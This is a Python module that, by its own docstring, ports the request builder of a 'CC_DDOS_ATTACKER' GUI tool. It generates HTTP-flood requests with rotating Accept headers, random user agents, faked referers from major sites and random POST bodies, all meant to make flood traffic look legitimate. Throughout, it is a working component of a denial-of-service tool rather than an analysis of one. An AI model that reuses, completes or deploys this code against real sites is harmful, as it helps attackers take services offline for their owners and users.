"""HTTP request builder — port of CC_DDOS_ATTACKER/Attack_GUI/http_request.py."""

import os
import random

from stress.net.utils import getuseragent, randomurl

_ACCEPT_ALL = [
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
    "Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n",
    "Accept-Encoding: gzip, deflate\r\n",
    "Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n",
    "Accept: text/html, application/xhtml+xml, application/xml;q=0.9, */*;q=0.8\r\n"
    "Accept-Language: en-US,en;q=0.5\r\nAccept-Charset: iso-8859-1\r\nAccept-Encoding: gzip\r\n",
    "Accept: application/xml,application/xhtml+xml,text/html;q=0.9, "
    "text/plain;q=0.8,image/png,*/*;q=0.5\r\nAccept-Charset: iso-8859-1\r\n",
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
    "Accept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\n"
    "Accept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n"
    "Accept-Charset: utf-8, iso-8859-1;q=0.5\r\n",
    "Accept: text/html, application/xhtml+xml, image/jxr, */*\r\n"
    "Accept-Encoding: gzip\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\n"
    "Accept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n",
    "Accept-Language: en-US,en;q=0.5\r\n",
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
    "Accept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\n",
]

_REFERERS = [
    "https://www.google.com/search?q=",
    "https://check-host.net/",
    "https://www.facebook.com/",
    "https://www.youtube.com/",
    "https://www.bing.com/search?q=",
    "https://r.search.yahoo.com/",
    "https://www.usatoday.com/search/results?q=",
    "https://help.baidu.com/searchResult?keywords=",
    "https://steamcommunity.com/market/search?q=",
    "https://play.google.com/store/search?q=",
    "https://www.qwant.com/search?q=",
]


def GenReqHeader(
    method: str,
    target: str,
    path: str,
    data: str = "",
    cookies: str = "",
) -> str:
    method = method.lower()
    if method in ("get", "head"):
        connection = "Connection: Keep-Alive\r\n"
        if cookies:
            connection += f"Cookies: {cookies}\r\n"
        accept = random.choice(_ACCEPT_ALL)
        referer = f"Referer: {random.choice(_REFERERS)}{target}{path}\r\n"
        ua = f"User-Agent: {getuseragent()}\r\n"
        return referer + ua + accept + connection + "\r\n"

    # POST
    post_host = f"POST {path} HTTP/1.1\r\nHost: {target}\r\n"
    content = (
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "X-requested-with:XMLHttpRequest\r\n"
    )
    refer = f"Referer: http://{target}{path}\r\n"
    ua = f"User-Agent: {getuseragent()}\r\n"
    accept = random.choice(_ACCEPT_ALL)
    body = data if data else os.urandom(16).hex()
    length = f"Content-Length: {len(body)} \r\nConnection: Keep-Alive\r\n"
    if cookies:
        length += f"Cookies: {cookies}\r\n"
    return post_host + accept + refer + content + ua + length + "\n" + body + "\r\n\r\n"


def ParseUrl(original_url: str) -> tuple[str, str, int, str]:
    """Return (target_host, path, port, protocol)."""
    url = original_url.strip()
    if url.startswith("https://"):
        url = url[8:]
        protocol = "https"
        default_port = 443
    elif url.startswith("http://"):
        url = url[7:]
        protocol = "http"
        default_port = 80
    else:
        raise ValueError(f"URL must start with http:// or https://: {original_url!r}")

    parts = url.split("/", 1)
    host_part = parts[0]
    path = "/" + parts[1] if len(parts) > 1 else "/"

    host_check = host_part.split(":")
    if len(host_check) == 2:
        target = host_check[0]
        port = int(host_check[1])
    else:
        target = host_check[0]
        port = default_port

    return target, path, port, protocol
